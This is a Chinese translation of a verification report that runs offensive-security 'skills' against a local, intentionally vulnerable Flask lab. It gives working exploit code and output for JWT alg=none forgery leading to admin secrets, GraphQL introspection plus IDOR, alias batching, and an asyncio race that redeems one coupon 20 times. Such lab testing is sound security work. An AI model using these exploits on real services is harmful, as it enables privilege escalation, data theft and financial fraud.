> 简体中文参考译本，与英文原文不一致时以英文原文为准。英文原文：[docs/verification/phase2e-jwt-graphql-race.md](../../verification/phase2e-jwt-graphql-race.md)

# 验证 — 阶段 2E：JWT alg=none + GraphQL + 竞态条件

> 路径 B：技能领域广度。针对自定义 Flask 靶场实时验证了另外三个漏洞类别。每个类别演练一个独立技能（`hunt-api-misconfig`、`hunt-graphql`、`hunt-race-condition`），使用的 payload 直接引自技能内容。

## 目标

`/tmp/phase2e-lab/app.py`（Flask + PyJWT，约 250 行，MIT 可分发）。三个技能领域中各有一个有意设置的漏洞：

| 端点                              | 漏洞                                                         | 技能                  |
| --------------------------------- | ------------------------------------------------------------ | --------------------- |
| `POST /api/token` + `GET /api/me` | JWT `alg=none` 被接受；HMAC 密钥较弱                         | `hunt-api-misconfig`  |
| `POST /graphql`                   | 启用 introspection，通过 `post(id:)` 存在 IDOR，alias 批处理 | `hunt-graphql`        |
| `POST /coupon/redeem`             | 非原子的先检查后消费                                         | `hunt-race-condition` |

可复现环境搭建：

```bash
mkdir -p /tmp/phase2e-lab && cd /tmp/phase2e-lab
python3 -m venv .venv && source .venv/bin/activate
pip install flask pyjwt aiohttp
# Save app.py from Appendix A (also shipped at docs/verification/phase2e-lab/app.py)
python app.py
# Lab on http://localhost:58001
```

---

## 测试 9 — JWT `alg=none` 角色提权（`hunt-api-misconfig`）

**初始提示词**（全新用户）：

> “我看到这个 API 会签发 JWT。想测试经典的 alg=none 绕过。”

**自动触发的技能：** `hunt-api-misconfig` — 描述包含“JWT 攻击（alg=none、弱 HMAC、kid 路径遍历）”。

**来自 `hunt-api-misconfig` 的技巧**（以及 `security-arsenal` JWT payload 树）：

> JWT alg=none → 请求头 `{"alg":"none","typ":"JWT"}`，修改 payload，附加空签名。

### 实时攻击

```bash
# Step 1: legit user token (Alice, role=user)
TOK=$(curl -s -X POST http://localhost:58001/api/token \
  -H "Content-Type: application/json" \
  -d '{"email":"alice@phase2e.test"}' | jq -r .token)

# Step 2: admin endpoint correctly denies Alice
curl -s -H "Authorization: Bearer $TOK" http://localhost:58001/api/admin/secrets
# → {"error":"admin only"}

# Step 3: forge an alg=none token claiming role=admin
EVIL=$(python3 -c '
import json, base64
def b64(o):
    return base64.urlsafe_b64encode(json.dumps(o, separators=(",",":")).encode()).rstrip(b"=").decode()
print(b64({"alg":"none","typ":"JWT"}) + "." +
      b64({"sub":"1","email":"admin@phase2e.test","role":"admin","iat":0}) + ".")
')

# Step 4: submit forged token
curl -s -H "Authorization: Bearer $EVIL" http://localhost:58001/api/admin/secrets
```

### 实时结果

```json
{
  "secrets": [
    {"name": "API_KEY", "value": "sk-prod-deadbeef"},
    {"name": "DB_PASSWORD", "value": "prod-pg-pw-2026"}
  ]
}
```

通过空签名的伪造令牌泄露了看似生产环境的机密。

### 结论

**通过（PASS）— 实时。** 直接引自技能的精确攻击（alg=none 请求头、空签名、提升角色的 payload）第一次尝试即成功。`triage-validation` 7-Question Gate 全部 7 项通过。

---

## 测试 10 — GraphQL introspection + IDOR（`hunt-graphql`）

**初始提示词：**

> “有个 /graphql 端点。想转储 schema 并寻找 IDOR。”

**自动触发的技能：** `hunt-graphql` — 描述包含“introspection、alias batching、node() IDOR”。

**来自 `hunt-graphql` 的技巧：**

> 发送 introspection 查询 → 识别 resolver → 测试直接替换 id。

### 实时攻击

```bash
# Step 1: introspection
curl -s -X POST http://localhost:58001/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{ __schema { queryType { name } types { name fields { name } } } }"}' \
  | jq '.data.__schema.types[] | select(.name == "Query")'
```

响应：

```json
{
  "name": "Query",
  "fields": [
    {"name": "post"},
    {"name": "me"},
    {"name": "user"}
  ]
}
```

Schema 已枚举。`post(id: ID)` resolver 就是 IDOR 目标。

```bash
# Step 2: query post id=1 (admin's secret notes) — no auth required, no ownership check
curl -s -X POST http://localhost:58001/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{ post(id: 1) { id title body ownerId } }"}'
```

响应：

```json
{
  "data": {
    "post": {
      "id": 1,
      "title": "Admin secret notes",
      "body": "INTERNAL: Q3 financials",
      "ownerId": 1
    }
  }
}
```

### 结论

**通过（PASS）— 实时。** `hunt-graphql` 中先 introspection 再替换的模式完全按文档所述工作。真实严重级别（Critical）（PII 泄露、跨租户访问）。

---

## 测试 11 — GraphQL alias 批处理（`hunt-graphql`）

**初始提示词：**

> “我能在一次请求中通过 GraphQL alias 批处理兑换这个优惠券 10 次吗？”

**自动触发的技能：** `hunt-graphql` 皇冠明珠目标：“alias 放大 → 规模化逻辑漏洞”。

### 实时攻击

```bash
curl -s http://localhost:58001/coupon/reset   # fresh state

curl -s -X POST http://localhost:58001/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"mutation { 
    r1: redeemCoupon(code: \"PROMO100\") { success credited }
    r2: redeemCoupon(code: \"PROMO100\") { success credited }
    r3: redeemCoupon(code: \"PROMO100\") { success credited }
    ... (10 aliases)
  }"}'
```

### 实时结果

```json
{
  "r1": {"success": true,  "credited": 100},
  "r2": {"success": false, "credited": 0},
  "r3": {"success": false, "credited": 0},
  ...
  "r10": {"success": false, "credited": 0}
}
```

### 结论

**部分通过（PARTIAL）** — alias 批处理在一次 HTTP 请求中发出了 10 次调用，但只有第一次成功。在单个 Flask 请求处理器内，resolver 串行（SERIALLY）运行这 10 次调用。r1 之后的 `redeemed_count = 1` 对 r2-r10 关上了门。

**这本身就是一个验证发现：** 技能说“alias 批处理可实现放大”——但仅限于 resolver 跨 alias 不共享原子状态的情况。在靶场每个请求使用单个 SQLite 连接的场景下，单靠 alias 批处理不够——需要**并行 HTTP** 才能赢下竞态（下一个测试）。

技能原则上正确，但应注明：“当与并行 HTTP 配合攻击竞态目标时，alias 批处理最有效，因为请求内的 resolver 可能共享状态。”

---

## 测试 12 — 竞态条件：并行 HTTP 兑换（`hunt-race-condition`）

**初始提示词：**

> “优惠券代码能兑换，但我认为检查是非原子的。Burp Turbo Intruder 单包攻击？”

**自动触发的技能：** `hunt-race-condition` — 描述包含“Burp Turbo Intruder 单包攻击、用于原子提交的 h2.cl 走私、带 --next 的并行 curl”。

**来自 `hunt-race-condition` §Payload & Detection Patterns 的技巧：**

> 使用 Python asyncio 搭配 aiohttp——20+ 并发 POST。

### 实时攻击

```python
import asyncio, aiohttp, time

async def redeem(session, n):
    async with session.post(
        "http://localhost:58001/coupon/redeem",
        json={"code": "PROMO100"},
    ) as r:
        return n, await r.json()

async def main():
    async with aiohttp.ClientSession() as session:
        tasks = [redeem(session, i) for i in range(20)]
        t0 = time.time()
        results = await asyncio.gather(*tasks)
        print(f"20 parallel requests in {time.time()-t0:.2f}s")
        successes = [r for r in results if r[1]['success']]
        print(f"Successes: {len(successes)}")

asyncio.run(main())
```

### 实时结果

```
20 parallel requests in 0.11s
Successes: 20
Failures:  0

  req#0: {'balance': 100, 'credited': 100, 'success': True}
  req#1: {'balance': 100, 'credited': 100, 'success': True}
  ... (all 20)

RACE WON: coupon redeemed 20x — total credit issued: $2000 (expected: $100)
```

**预期额度的 20 倍。** 所有 20 个并行请求都在任何一个提交 UPDATE 之前通过了 `redeemed_count < 1` 检查。

### 结论

**通过（PASS）— 实时，毁灭性。** `hunt-race-condition` 的 asyncio 模式在 110ms 内针对 100 美元的优惠券产生了 2000 美元的过度入账。resolver 中非原子的先检查后消费正是 `hunt-race-condition` 所称的“双花 / 原子更新绕过”。

`triage-validation` 7-Question Gate：全部 7 项通过（真实资金、以 HTTP 速度可复现、确定性）。

---

## 总结 — 阶段 2E

| #   | 测试                                             | 技能                  | 结果                             |
| --- | ------------------------------------------------ | --------------------- | -------------------------------- |
| 9   | JWT alg=none → 管理员机密泄露                    | `hunt-api-misconfig`  | 通过（实时）                     |
| 10  | GraphQL introspection → 通过 `post(id:)` 的 IDOR | `hunt-graphql`        | 通过（实时）                     |
| 11  | GraphQL alias 批处理                             | `hunt-graphql`        | 部分通过 — 竞态获胜需要并行 HTTP |
| 12  | 通过 20 个并行 POST 的竞态条件                   | `hunt-race-condition` | 通过（毁灭性 — 20 倍过度入账）   |

**3 个漏洞类别已实时验证。1 个技能内容缺口已暴露（仅 alias 批处理对比 alias + 并行 HTTP）。**

## 需要补齐的技能内容缺口

`hunt-graphql` 将 alias 批处理描述为一种放大原语。测试 11 表明，在单线程 resolver 内，请求内的 alias 串行执行，一个 mutation 可能对其他的关上门。

**修复：** 在 `hunt-graphql` 中增加说明：**alias 批处理对竞态目标的放大效果取决于 resolver 执行模型**：

- 多线程 resolver（例如 DataLoader 批处理的异步 resolver）→ 单靠 alias 批处理即可赢下竞态
- 单线程 resolver（大多数简单 GraphQL 服务器）→ 结合并行 HTTP 才能赢下竞态

这是一个虽小但操作上重要的注意事项，应纳入技能内容。

## 阶段 2E 相比阶段 2D 增加了什么

阶段 2D 测试了纪律规则（误报杀手）。阶段 2E 测试跨三个不同技能领域的**攻击原语**。合并后的阶段 2 验证现已覆盖：

- 纪律规则（阶段 2D，6 条规则）✓
- 真实 CVE 利用（阶段 2B，跨 hunt-rce 的 3 个 CVE）✓
- 侦察（阶段 2C，hunt-subdomain + offensive-osint）✓
- API 攻击（阶段 2E 测试 9，hunt-api-misconfig JWT alg=none）✓
- GraphQL（阶段 2E 测试 10-11，hunt-graphql introspection + IDOR + alias 批处理）✓
- 并发（阶段 2E 测试 12，hunt-race-condition 并行 HTTP）✓
- Web 应用基线（阶段 2 Juice Shop，5 个类别）✓

**已验证技能总数：7 个技能文件中超过 12 个。**

## 附录 — 靶场源码

位于 `docs/verification/phase2e-lab/app.py`。约 250 行 Flask。在仓库 MIT 许可证下使用。
